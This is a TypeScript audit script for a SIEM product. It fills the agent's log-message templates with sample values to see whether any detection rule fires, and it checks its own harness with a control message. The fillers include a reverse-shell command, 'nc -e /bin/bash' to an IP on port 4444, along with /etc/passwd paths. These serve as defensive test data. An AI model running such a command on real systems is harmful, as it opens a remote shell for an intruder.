/**
 * Does ANY shipped rule fire on the telemetry OUR OWN agent produces?
 *
 * The rule-vocabulary audit answers this for third-party log sources. It is the
 * wrong question for a deployment that cannot collect from those sources. The
 * ExSIEM agent is the telemetry an operator will actually have, and a module
 * that ships, runs, and produces events no rule reacts to is doing work nobody
 * ever sees — the same "coverage on paper" failure, one layer in.
 *
 * Method: take the message templates the agent emits (extracted from the source,
 * not invented), fill their interpolations with realistic values, and run every
 * enabled rule against the result. A module with ZERO matching rules is reported.
 *
 * A zero is a CANDIDATE, not a proven gap: some modules exist to feed the asset
 * inventory or UEBA rather than to trigger a rule, and a rule may key on the
 * structured category/action rather than the message. Confirm before acting.
 *
 * Usage: npx tsx tools/audit-agent-rule-coverage.ts
 */
if (!process.env.SESSION_SECRET) process.env.SESSION_SECRET = "x".repeat(48);
if (!process.env.FIELD_ENCRYPTION_KEY) process.env.FIELD_ENCRYPTION_KEY = "x".repeat(64);
process.env.EXSIEM_OFFLINE = process.env.EXSIEM_OFFLINE || "true";

import { readFileSync, readdirSync } from "fs";
import { join } from "path";

const AGENT_DIR = join(process.cwd(), "agent");

/** Realistic fillers so an interpolated template becomes a plausible event. */
function fill(t: string): string {
  return t
    .replace(/\$\{[^}]*path[^}]*\}/gi, "/etc/passwd")
    .replace(/\$\{[^}]*file[^}]*\}/gi, "/etc/passwd")
    .replace(/\$\{[^}]*(cmd|command)[^}]*\}/gi, "nc -e /bin/bash 10.0.0.5 4444")
    .replace(/\$\{[^}]*(user|account)[^}]*\}/gi, "root")
    .replace(/\$\{[^}]*(host|node)[^}]*\}/gi, "web01")
    .replace(/\$\{[^}]*(ip|addr)[^}]*\}/gi, "203.0.113.7")
    .replace(/\$\{[^}]*(port)[^}]*\}/gi, "4444")
    .replace(/\$\{[^}]*(proc|image|bin)[^}]*\}/gi, "/usr/bin/nc")
    .replace(/\$\{[^}]*(domain|dns|query)[^}]*\}/gi, "evil.example.test")
    .replace(/\$\{[^}]*(hash|sha)[^}]*\}/gi, "9b74c9897bac770ffc029102a200c5de2a3d4e5f60718293a4b5c6d7e8f90112")
    .replace(/\$\{[^}]*\}/g, "x");
}

/** Message templates, read out of the agent source rather than hand-written. */
function templates(): Array<{ module: string; text: string }> {
  const out: Array<{ module: string; text: string }> = [];
  for (const f of readdirSync(AGENT_DIR).filter((n) => n.startsWith("exsiem-") && n.endsWith(".js"))) {
    const src = readFileSync(join(AGENT_DIR, f), "utf8");
    const seen = new Set<string>();
    for (const m of src.matchAll(/message:\s*[`"]([^`"\n]{12,200})[`"]/g)) {
      const t = fill(m[1]);
      if (seen.has(t.slice(0, 60))) continue;
      seen.add(t.slice(0, 60));
      out.push({ module: f.replace(/\.js$/, ""), text: t });
    }
  }
  return out;
}

async function main(): Promise<void> {
  const rp: any = await import("../server/realtimePipeline");
  if (!(await rp.ensureRulesLoaded?.(60_000))) {
    console.log("❌ rules did not load — is the DB seeded and DATABASE_URL set?");
    process.exit(1);
  }
  // ── Control: prove the matcher works before trusting any zero ────────────
  // A message that is known to match shipped rules. If this scores zero the
  // harness is broken and every result below is meaningless, so stop rather than
  // print a table of zeros that reads like a product finding.
  const control = rp._fullScanMatchIds({
    message: "[550] Integrity checksum changed. file=/etc/passwd event=modified owner=root",
    tenantId: "default",
  });
  if (!control || control.size === 0) {
    console.log("❌ control message matched 0 rules — the matcher or rule set is not working.");
    console.log("   Refusing to report coverage: a uniform zero here is a harness fault, not a gap.");
    process.exit(1);
  }

  const tmpl = templates();

  console.log("\n═══════════════════════════════════════════════════════════════");
  console.log("  Does any rule fire on OUR OWN agent's telemetry?");
  console.log("═══════════════════════════════════════════════════════════════");
  console.log(`  message templates : ${tmpl.length} (extracted from agent/ source)`);

  const byModule = new Map<string, { total: number; covered: number; uncovered: string[] }>();
  for (const t of tmpl) {
    const entry = byModule.get(t.module) ?? { total: 0, covered: 0, uncovered: [] };
    entry.total++;
    // _fullScanMatchIds returns a SET. An earlier version of this tool read
    // `.length`, which is undefined on a Set, so every template scored zero and
    // the report claimed no rule reacts to any agent telemetry at all. A uniform
    // zero across every module is the signature of a broken harness, not a
    // finding — which is why the control below exists.
    const ids: Set<string> = rp._fullScanMatchIds({ message: t.text, tenantId: "default" });
    if (ids.size > 0) entry.covered++;
    else entry.uncovered.push(t.text.slice(0, 96));
    byModule.set(t.module, entry);
  }

  const rows = [...byModule.entries()].sort((a, b) => a[1].covered - b[1].covered);
  let silentModules = 0;
  console.log("");
  for (const [mod, e] of rows) {
    const flag = e.covered === 0 ? "  ← NO rule reacts to anything this module emits" : "";
    if (e.covered === 0) silentModules++;
    console.log(`  ${mod.padEnd(26)} ${String(e.covered).padStart(2)}/${e.total} templates matched${flag}`);
  }

  console.log("\n───────────────────────────────────────────────────────────────");
  console.log(`  modules whose telemetry triggers NOTHING: ${silentModules} of ${rows.length}`);
  console.log("───────────────────────────────────────────────────────────────");
  for (const [mod, e] of rows) {
    if (e.covered !== 0) continue;
    console.log(`\n  · ${mod}`);
    for (const u of e.uncovered.slice(0, 3)) console.log(`      ${u}`);
  }
  console.log("\n  A zero is a CANDIDATE, not a proven gap: some modules feed asset");
  console.log("  inventory or UEBA rather than a rule, and a rule may key on the");
  console.log("  structured category/action rather than the message text.");
  process.exit(0);
}

main().catch((e) => { console.error(e); process.exit(1); });
